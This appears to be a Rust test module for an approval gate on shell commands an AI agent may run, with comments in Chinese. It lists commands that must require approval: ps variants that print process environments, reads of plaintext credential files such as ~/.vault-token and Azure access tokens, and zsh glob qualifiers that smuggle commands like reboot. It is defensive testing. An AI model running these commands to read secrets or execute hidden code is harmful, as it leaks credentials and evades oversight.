    fn review_followups_after_pr33() {
        // macOS 的 ps -E 同样会打出进程的环境变量
        need("ps -E");
        need("ps -ax -E");
        need("ps -axE");
        // BSD 风格的 e 修饰符照旧要批准
        need("ps auxe");
        need("ps e");
        need("ps eww");
        // 选项值里的字母 e 不是修饰符,不能误拦
        ro("ps -o user,pid");
        ro("ps -o pid,etime");
        ro("ps -eo pid,user,etime,cmd");
        ro("ps -ef");
        ro("ps -u www-data");

        // journalctl --cursor-file 会把游标写进指定文件
        need("journalctl --cursor-file=/tmp/agent-cursor");
        need("journalctl -n 10 --cursor-file /tmp/c");
        need("journalctl --cursor-f=/tmp/c");
        ro("journalctl --cursor=s=abc");
        ro("journalctl --after-cursor=s=abc");

        // 常见的明文凭据文件
        need("cat ~/.config/gh/hosts.yml");
        need("cat ~/.vault-token");
        need("ls ~/.config/gcloud");
        need("cat ~/.azure/accessTokens.json");
    }

    /// zsh 的通配符限定符在展开文件名时能执行任意命令:`cat x(e:reboot:)`。
    /// bash 下是语法错误,但 zsh 是起任务前 shell 检查放行的对象 (#35)
    #[test]
    fn zsh_glob_qualifiers_need_approval() {
        need("cat /etc/hostname(e:reboot:)");
        need("ls /var/log/*(+reboot)");
        need("ls /var/log(e:/tmp/x.sh:)");
        need("ls /var/log/*(.)");
        need("ls (a|b)");
        need("ls a)");
    }
}
